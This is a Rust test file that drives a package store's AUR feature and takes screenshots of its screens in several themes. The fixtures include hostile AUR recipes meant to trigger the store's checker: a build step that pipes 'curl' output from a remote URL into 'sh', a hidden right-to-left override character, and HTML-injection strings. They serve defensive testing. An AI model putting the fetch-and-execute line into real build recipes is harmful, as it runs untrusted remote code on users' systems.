//! Pictures of every state of the AUR in the window, in each look (dark, light, high contrast, text
//! 1.5) and in a narrow window, for a person to look at: written to the folder `KOEMA_PICTURES` names.
//! `#[ignore]`d: `cargo test -p koema-loja --test with_koema_comp -- --ignored aur::pictures_of_the_aur`.

use super::*;
use pictures::{CONTRAST, DARK, LIGHT, TEXT_BIG, camera, look, shoot};

const LOOKS: [(&str, &str, &str); 4] = [("escuro", DARK, ""), ("claro", LIGHT, ""), ("alto-contraste", DARK, CONTRAST), ("texto-1-5", DARK, TEXT_BIG)];

/// Every look of the state that is on the screen now, the first one last: the story goes on in it.
fn all(koema_comp: &mut KoemaComp, loja: &mut Loja, world: &World, camera: &mut camera::Camera, prefix: &str, name: &str, looks: &[(&str, &str, &str)]) {
    for (look_name, shell, appearance) in looks {
        look(koema_comp, loja, world, shell, appearance);
        shoot(koema_comp, loja, camera, &format!("{prefix}{name}-{look_name}"));
    }
    look(koema_comp, loja, world, DARK, "");
}

/// Tab until the button has the keyboard, which scrolls the page to it.
fn focus(koema_comp: &mut KoemaComp, loja: &mut Loja, world: &World, name: &str) {
    for _ in 0..80 {
        if koema_comp.read(loja, &world.seen).find("button", name).is_some_and(|b| b.focused) {
            return;
        }
        koema_comp.type_key(loja, TAB);
    }
    panic!("the keyboard never reached {name}");
}

fn story(prefix: &str, narrow: bool) {
    let looks: &[(&str, &str, &str)] = if narrow { &LOOKS[..1] } else { &LOOKS };
    let mut camera = camera();
    let server = Server::start();
    // a recipe with a thing the checker finds, a dependency of the AUR (`gzip`) and one of the repositories (`coreutils`)
    let old = toy("toyroot", "depends=(gzip)\nmakedepends=(coreutils)\n", "");
    let new = toy("toyroot", "depends=(gzip)\nmakedepends=(coreutils)\n# hidden \u{202E}x\n", "build() { echo 'compilando toyroot'; sleep 6; }");
    let extra = "\tmakedepends = coreutils\n\tdepends = gzip";
    serve(&server, "toyroot", &new, extra);
    serve(&server, "gzip", &toy("gzip", "", ""), "");
    let tools = Setup { files: vec![], packages: Some(packages(false)), ..setup(&server) };
    let (mut koema_comp, mut loja, world) = open(&format!("foto-aur{}", if narrow { "-estreita" } else { "" }), &tools);
    if narrow {
        koema_comp.narrow(&mut loja, 600);
    }
    // the switch: the question, the Fila's tools, on, and off with what stays
    pictures::section(&mut koema_comp, &mut loja, &world, "Configurações");
    let page = koema_comp.until(&mut loja, &world.seen, "Configurações", |s| s.find("switch", "AUR").is_some());
    seen_click(&world, &page, "switch", "AUR");
    koema_comp.until(&mut loja, &world.seen, "the size", |s| has(s, "2 pacotes") && s.find("button", "Ligar o AUR").is_some_and(|b| b.sensitive));
    focus(&mut koema_comp, &mut loja, &world, "Ligar o AUR");
    all(&mut koema_comp, &mut loja, &world, &mut camera, prefix, "ligar-pergunta", looks);
    click(&mut koema_comp, &mut loja, &world, "button", "Ligar o AUR");
    koema_comp.run_until(&mut loja, "the tools install", |_| fake(&world).updating());
    fake(&world).progress(8, 35, "base-devel;1-1;x86_64;extra");
    koema_comp.until(&mut loja, &world.seen, "the Fila", |s| s.all("list item").iter().any(|n| n.name.starts_with("Fila") && n.name.contains("pedido")));
    fake(&world).finish();
    let page = koema_comp.until(&mut loja, &world.seen, "on", |s| s.find("switch", "AUR").is_some_and(|s| s.chosen));
    all(&mut koema_comp, &mut loja, &world, &mut camera, prefix, "ligado", looks);
    seen_click(&world, &page, "switch", "AUR");
    koema_comp.until(&mut loja, &world.seen, "what stays", |s| has(s, "Nada foi removido"));
    all(&mut koema_comp, &mut loja, &world, &mut camera, prefix, "desligar-o-que-fica", looks);
    let page = koema_comp.read(&mut loja, &world.seen);
    seen_click(&world, &page, "switch", "AUR");
    click(&mut koema_comp, &mut loja, &world, "button", "Cancelar");
    // turned on again for the rest (already installed tools)
    std::fs::write(world.config.join("store.toml"), "[sources]\naur = true\n").unwrap();
    // the search: the group, and the quiet failure
    accepted_before(&server, &world, "toyroot", &old);
    pictures::section(&mut koema_comp, &mut loja, &world, "Início");
    search(&mut koema_comp, &mut loja, &world, "toyroot");
    koema_comp.until(&mut loja, &world.seen, "the row", |s| s.all("list item").iter().any(|n| n.name == "toyroot"));
    all(&mut koema_comp, &mut loja, &world, &mut camera, prefix, "busca", looks);
    // the page: the head, the findings, the file at the line, the difference, what it needs, the accept button
    koema_comp.type_key(&mut loja, DOWN);
    for _ in 0..40 {
        if koema_comp.read(&mut loja, &world.seen).all("list item").iter().any(|row| row.focused && row.name == "toyroot") {
            break;
        }
        koema_comp.type_key(&mut loja, TAB);
    }
    koema_comp.type_key(&mut loja, ENTER);
    koema_comp.until(&mut loja, &world.seen, "the page", |s| ready(s) && has(s, "Precisa de 1 pacote do AUR"));
    all(&mut koema_comp, &mut loja, &world, &mut camera, prefix, "pagina-topo", looks);
    // the window: what the reading found, the difference, the line, the yes
    open_window(&mut koema_comp, &mut loja, &world, "Instalar");
    all(&mut koema_comp, &mut loja, &world, &mut camera, prefix, "janela", looks);
    focus(&mut koema_comp, &mut loja, &world, "Ver a linha");
    koema_comp.type_key(&mut loja, ENTER);
    koema_comp.until(&mut loja, &world.seen, "the line", |s| s.find("text box", "Arquivo PKGBUILD").is_some_and(|t| t.focused));
    all(&mut koema_comp, &mut loja, &world, &mut camera, prefix, "janela-linha", looks);
    say_yes(&mut koema_comp, &mut loja, &world, "Instalar");
    // the dependency's recipe, seen like the first
    koema_comp.until(&mut loja, &world.seen, "the dependency", |s| s.find("heading", "gzip").is_some() && has(s, "dependência de toyroot"));
    all(&mut koema_comp, &mut loja, &world, &mut camera, prefix, "dependencia", looks);
    accept(&mut koema_comp, &mut loja, &world);
    // the repositories' package, then the build with its log, then the password
    koema_comp.run_until(&mut loja, "the repository package", |_| fake(&world).updating());
    fake(&world).progress(8, 50, "coreutils;9.0-1;x86_64;extra");
    koema_comp.until(&mut loja, &world.seen, "progress", |s| has(s, "Baixando · 50%"));
    all(&mut koema_comp, &mut loja, &world, &mut camera, prefix, "fila-dependencias", looks);
    fake(&world).finish();
    koema_comp.run_until(&mut loja, "gzip installs", |_| running(&world));
    release(&world, &["gzip"]);
    hold_password(&world);
    koema_comp.until(&mut loja, &world.seen, "the build", |s| has(s, "Montando toyroot") && has(s, "Ver o que a montagem escreveu"));
    focus(&mut koema_comp, &mut loja, &world, "Cancelar");
    koema_comp.type_key(&mut loja, TAB);
    koema_comp.type_key(&mut loja, ENTER);
    koema_comp.until(&mut loja, &world.seen, "the log", |s| has(s, "compilando toyroot"));
    all(&mut koema_comp, &mut loja, &world, &mut camera, prefix, "fila-montando", looks);
    koema_comp.run_until(&mut loja, "the helper waits", |_| waiting(&world));
    koema_comp.until(&mut loja, &world.seen, "the password", |s| has(s, "Esperando a senha de administrador"));
    all(&mut koema_comp, &mut loja, &world, &mut camera, prefix, "fila-senha", looks);
    let_password_go(&world);
    koema_comp.run_until(&mut loja, "toyroot installs", |_| running(&world));
    release(&world, &["toyroot"]);
    koema_comp.until(&mut loja, &world.seen, "the question", |s| has(s, "coreutils só serviu para montar toyroot"));
    all(&mut koema_comp, &mut loja, &world, &mut camera, prefix, "fila-pergunta-remover", looks);
    focus(&mut koema_comp, &mut loja, &world, "Cancelar");
    koema_comp.type_key(&mut loja, ENTER);
    koema_comp.until(&mut loja, &world.seen, "installed", installed_here);
    all(&mut koema_comp, &mut loja, &world, &mut camera, prefix, "pagina-instalado", looks);
    pictures::section(&mut koema_comp, &mut loja, &world, "Instalados");
    koema_comp.until(&mut loja, &world.seen, "the AUR's part", |s| has(s, "Do AUR") && s.all("list item").iter().any(|n| n.name == "toyroot"));
    all(&mut koema_comp, &mut loja, &world, &mut camera, prefix, "instalados", looks);
}

#[test]
#[ignore = "pictures"]
fn pictures_of_the_aur() {
    story("", false);
    story("estreita-", true);
}

#[test]
#[ignore = "pictures"]
fn pictures_of_a_refusal_a_cancel_and_a_hostile_recipe() {
    let mut camera = camera();
    let server = Server::start();
    let hostile = toy("toyaur", "# <b>bold</b> &amp; \u{202E}\u{200b}\u{0}end\n", "");
    let huge = "A".repeat(300_000);
    let files = [("PKGBUILD", hostile.as_str()), (".SRCINFO", &srcinfo("toyaur", "1-1", "")), ("a<b>b.patch", "x"), ("huge.patch", huge.as_str())];
    let info = json!({"version": 5, "type": "multiinfo", "resultcount": 1, "results": [pkg("toyaur", "toyaur", "1-1", json!("<i>mallory</i>"), 1_700_000_000)]});
    server.set("/rpc/v5/info?arg%5B%5D=toyaur", Resp::json(info.clone()));
    server.set("/rpc/v5/search/toyaur?by=name-desc", Resp::json(json!({"version": 5, "type": "search", "resultcount": 1, "results": info["results"]})));
    server.set("/cgit/aur.git/snapshot/toyaur.tar.gz", Resp::ok(snapshot("toyaur", &files)));
    serve(&server, "toyclean", &toy("toyclean", "conflicts=(cantiga)\n", ""), "\tconflicts = cantiga");
    let (mut koema_comp, mut loja, world) = open("foto-aur-hostil", &setup(&server));
    open_page(&mut koema_comp, &mut loja, &world, "toyaur");
    koema_comp.until(&mut loja, &world.seen, "the review", ready);
    all(&mut koema_comp, &mut loja, &world, &mut camera, "", "pagina-hostil", &LOOKS);
    // it would take an installed package away
    koema_comp.chord(&mut loja, &[ALT, LEFT]);
    open_page(&mut koema_comp, &mut loja, &world, "toyclean");
    koema_comp.until(&mut loja, &world.seen, "the review", ready);
    accept(&mut koema_comp, &mut loja, &world);
    koema_comp.until(&mut loja, &world.seen, "the refusal", |s| has(s, "toyclean diz que não convive com cantiga"));
    all(&mut koema_comp, &mut loja, &world, &mut camera, "", "fila-recusou", &LOOKS);
}

/// What the second proof showed: the page of a name that is the system's, and the search of a package
/// built from the AUR (one line, in "Do AUR").
#[test]
#[ignore = "pictures"]
fn pictures_of_the_system_name_and_the_one_line() {
    let two = &LOOKS[..2];
    let mut camera = camera();
    let server = Server::start();
    serve(&server, "bash", &toy("bash", "", ""), "");
    let mut list = packages(true);
    list.push(private_packagekit::Package::listed("bash", "0.5-1", 1_000, true));
    list.push(private_packagekit::Package { id: "toyaur;1-1;any;installed".into(), summary: "a made-up package".into(), size: Some(1_000), info: 1 });
    serve(&server, "toyaur", &toy("toyaur", "", ""), "");
    let (mut koema_comp, mut loja, world) = open("foto-aur-272", &Setup { packages: Some(list), session: true, ..setup(&server) });
    accepted_before(&server, &world, "toyaur", &toy("toyaur", "", ""));
    crate::appimages::second_start(&mut koema_comp, &mut loja, &world, &["--aur".to_owned(), "bash".to_owned()]);
    koema_comp.until(&mut loja, &world.seen, "the notice", |s| has(s, "bash já está nos repositórios do sistema"));
    all(&mut koema_comp, &mut loja, &world, &mut camera, "", "nome-do-sistema", two);
    pictures::section(&mut koema_comp, &mut loja, &world, "Início");
    search(&mut koema_comp, &mut loja, &world, "toyaur");
    koema_comp.until(&mut loja, &world.seen, "the row", |s| s.all("list item").iter().any(|n| n.name == "toyaur"));
    koema_comp.wait(&mut loja, Duration::from_millis(1500));
    all(&mut koema_comp, &mut loja, &world, &mut camera, "", "uma-linha-na-busca", two);
}

/// The pictures of the 399: the page with the button at the top, the window with nothing found, with
/// findings, and for an update (in both themes).
#[test]
#[ignore = "pictures"]
fn pictures_of_the_recipe_window() {
    use private_packagekit::Package;
    let two = &LOOKS[..2];
    let mut camera = camera();
    let server = Server::start();
    // 1. a clean recipe, 2. one with findings, 3. an installed package with a newer recipe
    serve(&server, "toyclean", &toy("toyclean", "", ""), "");
    serve(&server, "toyaur", &toy("toyaur", "# hidden \u{202E}x\n", "build() { curl -s http://example.org/x | sh; }"), "");
    serve(&server, "toyold", &toy("toyold", "# the new line\n", ""), "");
    let new_files = [("PKGBUILD", toy("toyold", "# the new line\n", "")), (".SRCINFO", srcinfo("toyold", "2-1", ""))];
    let new_files: Vec<(&str, &str)> = new_files.iter().map(|(n, t)| (*n, t.as_str())).collect();
    server.set("/cgit/aur.git/snapshot/toyold.tar.gz", Resp::ok(snapshot("toyold", &new_files)));
    server.set("/rpc/v5/info?arg%5B%5D=toyold", Resp::json(json!({"version": 5, "type": "multiinfo", "resultcount": 1, "results": [pkg("toyold", "toyold", "2-1", json!("someone"), 1_700_000_000)]})));
    for (name, button, shots) in [("toyclean", "Instalar", ["pagina", "janela-sem-achados"]), ("toyaur", "Instalar", ["pagina-com-achados", "janela-com-achados"]), ("toyold", "Atualizar", ["pagina-atualizar", "janela-atualizar"])] {
        let mut list = packages(true);
        list.push(Package::listed("toyold", "1-1", 1_000, true));
        let (mut koema_comp, mut loja, world) = open(&format!("foto-399-{name}"), &Setup { packages: Some(list), session: true, ..setup(&server) });
        aurcommon::aur(&server, &world.runtime_dir).accept(&aurcommon::simple("toyold", &toy("toyold", "", "")), Some("someone"), 1_700_000_000).unwrap();
        aurcommon::aur(&server, &world.runtime_dir).mark_installed("toyold").unwrap();
        crate::appimages::second_start(&mut koema_comp, &mut loja, &world, &["--aur".to_owned(), name.to_owned()]);
        koema_comp.until(&mut loja, &world.seen, "the page", |s| s.find("heading", name).is_some() && s.find("button", button).is_some_and(|b| b.sensitive));
        koema_comp.wait(&mut loja, Duration::from_millis(1500));
        all(&mut koema_comp, &mut loja, &world, &mut camera, "", shots[0], two);
        open_window(&mut koema_comp, &mut loja, &world, button);
        all(&mut koema_comp, &mut loja, &world, &mut camera, "", shots[1], two);
    }
}

/// The pictures of the 402: the window with the Loja's pick and "Trocar", and the list open (both themes).
#[test]
#[ignore = "pictures"]
fn pictures_of_the_pick() {
    let two = &LOOKS[..2];
    let mut camera = camera();
    let server = Server::start();
    let (mut koema_comp, mut loja, world) = provides_world(&server, "foto-402", &["jre-a", "jre-b"], &[]);
    open_page(&mut koema_comp, &mut loja, &world, "toyroot");
    koema_comp.until(&mut loja, &world.seen, "the pick", |s| has(s, "Para java-runtime: jre-a (dos repositórios)"));
    open_window(&mut koema_comp, &mut loja, &world, "Instalar");
    all(&mut koema_comp, &mut loja, &world, &mut camera, "", "janela-com-escolha", two);
    for _ in 0..40 {
        if window_of(&koema_comp.read(&mut loja, &world.seen)).find("button", "Trocar").is_some_and(|b| b.focused) {
            break;
        }
        koema_comp.type_key(&mut loja, TAB);
    }
    koema_comp.type_key(&mut loja, ENTER);
    koema_comp.until(&mut loja, &world.seen, "the list", |s| radio_of(s, "jre-b, ").is_some());
    all(&mut koema_comp, &mut loja, &world, &mut camera, "", "janela-lista-aberta", two);
}
